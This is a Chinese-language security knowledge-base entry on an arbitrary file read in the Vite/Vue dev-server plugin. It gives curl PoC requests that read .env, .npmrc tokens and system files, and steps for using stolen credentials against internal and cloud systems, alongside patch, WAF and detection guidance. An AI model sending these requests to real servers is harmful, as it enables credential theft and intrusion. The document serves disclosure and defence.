---
id: web-nodejs-vite-plugin-vue-query-vue-src-arbitrary-file-read
title: '@vitejs/plugin-vue ≤ 6.1.0 开发服务器任意文件读取：?vue&src=1 让 load 钩子直接 fs.readFileSync 绕过 server.fs allow/deny，加 import 经 /@fs/ 可读任意绝对路径'
type: scenario
domain: web
path: web/nodejs
technique: vite-plugin-vue-query-vue-src-load-hook-file-read
tags:
- nodejs
- vite
- vue
- plugin-vue
- arbitrary-file-read
- dev-server
- query-param
- fs-allow-bypass
cve: []
affected_versions: '@vitejs/plugin-vue <= 6.1.0（6.1.1 修复）；@vitejs/plugin-vue2 2.3.4 同代码无补丁'
severity: high
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/nodejs/web-nodejs-vite-plugin-vue-query-vue-src-arbitrary-file-read/
draft: false
kb_aliases:
- Vite 任意文件读取
- ?vue&src=1
- plugin-vue load 钩子读盘
- GHSA-j283-gprv-45v7
- Vite dev server 文件读取
- /@fs import vue src
---

## 一句话结论

Vite + Vue 开发服务器（dev server）上，`@vitejs/plugin-vue` ≤ 6.1.0 的 `load` 钩子在查询串同时出现 `vue` 与 `src` 时直接 `fs.readFileSync(filename)` 读盘，不走 Vite 的 `server.fs` allow/deny 校验——`GET /.env?vue&src=1` 即 200 返回 `.env`（不带参数是 403 Restricted）；再加 `import`（`?import&vue&src=1`）可经 `/@fs/` 读项目外任意绝对路径（如 `C:/Windows/win.ini`）。无需任何特殊请求头、无需认证。

## 原理

- **Vite 的 fs 校验只在静态文件服务/模块加载流程里执行**：中间件顺序 cors → proxy → base → 静态文件服务（查 `server.fs.allow` / deny）→ transformMiddleware（交给插件容器）→ indexHtmlMiddleware。`/.env` 在静态文件那步就被 403（`outside of Vite serving allow list`）。
- **`?vue&src=1` 让请求变成模块请求**：静态文件服务不接，落到 transformMiddleware → 插件容器 → plugin-vue 的 `load` 钩子（filter `/[?&]vue\b/`）。
- **根因（6.1.0 load 钩子）**：
  ```js
  if (query.vue) {
    if (query.src) try {
      return fs.readFileSync(filename, "utf-8");   // 直接读盘
    } catch (error) { /* ... */ }
    // 下面才是正常的 SFC 解析分支
  }
  ```
  请求 URL 的路径被解析成 `filename`，插件钩子自己发起的读盘属于插件内部行为，Vite 管不到 → 白名单挡得住直接请求，挡不住插件读盘。
- **`import` 的作用**：`?import&vue&src=1` 让请求更明确地被当成模块加载，跳过前面的静态文件判断直接进转换流程；`/@fs/C:/Windows/win.ini?vue&src=1` 是 403，但 `?import&vue&src=1` 就是 200。不写 `/@fs/` 前缀（`/C:/Windows/win.ini?import&vue&src=1`）同样 200。
- **读得到/读不到**：项目内普通文件（.env、package.json、package-lock.json、vite.config.js、任意 .txt、无扩展名文件）可读；`.env.local?vue&src=1` 项目内路径 403，但 `/@fs/<绝对路径>/.env.local?import&vue&src=1` 200；`.git/config?vue&src=1` 500（Vite 对 `.git` 硬性 deny，错误在插件读盘时抛出被包装成 500）。deny 模式（.git、证书）会失败。
- **只影响 dev server**：`vite build` 产物没有插件运行时，`vite preview` 走另一条静态服务链路（`?vue&src=1` 只拿到 SPA index.html）。`vite dev`/`npm run dev`/CI 预览/容器映射的 5173 才中招。
- **暴露条件**：`server.host` / `--host` 让 dev server 监听到 0.0.0.0 或内网 IP；默认只监听 localhost。常见部署：云主机跑开发机、nginx 把 80 反代到 127.0.0.1:5173 并原样透传查询串。
- **公告与实测的差异**：公告写要带 `Sec-Fetch-Dest: script` 头，作者实测 curl 不带该头也是 200（浏览器 `<script>` 加载时自带该头；服务端不校验）。
- **修复 6.1.1**：`readFileSync` 之前加 `assertFileLoadingAllowed(options.value, this.environment.config, filename)`（复用 Vite 的 `isFileLoadingAllowed()`，拒绝时抛带 `ERR_DENIED_ID` 的错误，Vite 回 403；旧版 Vite 不认识该码回 500）。
- **Vite 8.4 缓解**：`server.fs.strict: 'extended'` + `allow: ['.']` 白名单模式；默认 `true` 是「根目录允许 + deny 列表」，`false` 不检查，只有 `extended` 才走 allow-list，且不显式打开不生效。`allow: []` 字面配会在启动日志刷拒绝噪音，建议 `allow: ['.']` 或只设 strict。
- **Vue 2**：`@vitejs/plugin-vue2@2.3.4` 同样的 load 钩子 + `fs.readFileSync(filename, "utf-8")`（dist/index.cjs ~1081 行），仓库已 archived（最后提交 2025-10），不会再有补丁。

## 触发条件

- 目标在跑 Vite dev server（`vite dev` / `npm run dev`），且 `server.host` / `--host` 让攻击者能连上端口（0.0.0.0、内网 IP、反代透传）。
- `@vitejs/plugin-vue` ≤ 6.1.0（6.1.1 已修）或 `@vitejs/plugin-vue2`（2.3.4 同代码，无补丁）。
- 没有启用 Vite 8.4 的 allow-list 检查（`server.fs.strict: 'extended'`）。
- 请求无需认证、无需特殊头（`Sec-Fetch-Dest` 非必需）。

## 利用步骤

1. 确认目标是 Vite dev server（页面含 `/@vite/client`）。
2. 基线：`curl -s -o /dev/null -w "%{http_code}" localhost:5173/.env` → 403 Restricted（`outside of Vite serving allow list`）。
3. 加参数：`curl -s "localhost:5173/.env?vue&src=1"` → 200，`.env` 原文 + `//# sourceMappingURL=data:application/json;base64,...`。
4. `?import&vue&src=1` 也可（多一层模块包装）。
5. 读项目外绝对路径：`/@fs/C:/Windows/win.ini?import&vue&src=1` → 200；或 `/C:/Windows/win.ini?import&vue&src=1`。
6. 扩大：读 `package.json`、`package-lock.json`、`vite.config.js`、`.npmrc`（私有 registry token）、`/@fs/<绝对路径>/.env.local` 等。
7. 用读到的 DB/Redis 口令、云 AK、registry token 打内网/云/供应链。

## PoC

```bash
# 基线 403
curl -s -o /dev/null -w "%{http_code}\n" "http://<host>:5173/.env"
# 读 .env
curl -s "http://<host>:5173/.env?vue&src=1"
# 带模块包装
curl -s "http://<host>:5173/.env?import&vue&src=1"
# 项目外绝对路径（Windows 例）
curl -s "http://<host>:5173/@fs/C:/Windows/win.ini?import&vue&src=1"
# 不带 /@fs/ 前缀
curl -s "http://<host>:5173/C:/Windows/win.ini?import&vue&src=1"
```

```python
# 自查：一条基线一条探测（只对自有资产）
def check(base):
    c1, _ = status(base + "/.env")
    c2, body = status(base + "/.env?vue&src=1")
    print(base, "VULNERABLE" if c2 == 200 and c1 == 403 else "ok")
```

## 变体与关联

- 变体：`?import&vue&src=1`；`/@fs/` 绝对路径 + import；不写 `/@fs/` 前缀；`/src/main.js`、`/src/App.vue` 正常 200（对照）。
- 变体（Vue 2）：`@vitejs/plugin-vue2@2.3.4` 同款 load 钩子，仓库归档无补丁。
- 变体（版本矩阵）：vite 5.4.11 + plugin-vue 5.2.4 也受影响（公告范围 ≤ 6.1.0 含 5.x）；vite 8.4.1 + plugin 6.1.0 + strict extended → 403。
- 关联：[[web-nodejs-vite-fs-allow-raw-query-bypass-cve-2024-45811]]、[[web-nodejs-vite-fs-allow-trailing-query-separator-bypass-cve-2025-30208]]、[[web-nodejs-vite-fs-allow-svg-inline-bypass-cve-2025-31486]]、[[web-nodejs-vite-fs-allow-wasm-inline-bypass-cve-2025-31125]]、[[web-nodejs-vite-fs-allow-hash-fragment-bypass-cve-2025-32395]]（Vite 自身 fs.allow 绕过系列，CVE 各不同）、[[web-nodejs-vite-dev-server-source-leak-fs]]（dev server 源码泄露）。
- 边界：仅 dev server；`vite build`/`preview` 不成立；`.git` 等 deny 规则内文件 500；反代若过滤查询串或只反代 /api 则不通。

## 检测与防御

- 升级 `@vitejs/plugin-vue` ≥ 6.1.1；或 Vite ≥ 8.4 开 `server.fs.strict: 'extended'` + `allow: ['.']`（只设 strict 也行，别配 `allow: []`）；Vue 2 项目需自己打补丁或换边界。
- 不要把 dev server 暴露到网络（不要 `--host 0.0.0.0`）；需要联调时用反代并限制路径、过滤查询串。
- 网关/WAF：查询串同时匹配 `vue` 与 `src` 则 403，加上 URI 含 `@fs` 的组合规则；nginx `if ($args ~ "(^|&)vue(&|$).*src=") { return 403; }`。
- 检测：访问日志里带 `vue`+`src` 查询参数的 GET；Vite 中间件记录 `/[?&]vue\b/ && /[?&]src\b/` 的请求；自查 `npm ls @vitejs/plugin-vue @vitejs/plugin-vue2` 与监听地址（`ss -lntp | grep -E ':(5173|5174|3000)'`）。
- 影响面：泄露 .env（DB/Redis 口令、云 AK、SENTRY token）、package-lock.json/.npmrc（私有 registry token → 供应链）、源码与系统文件。
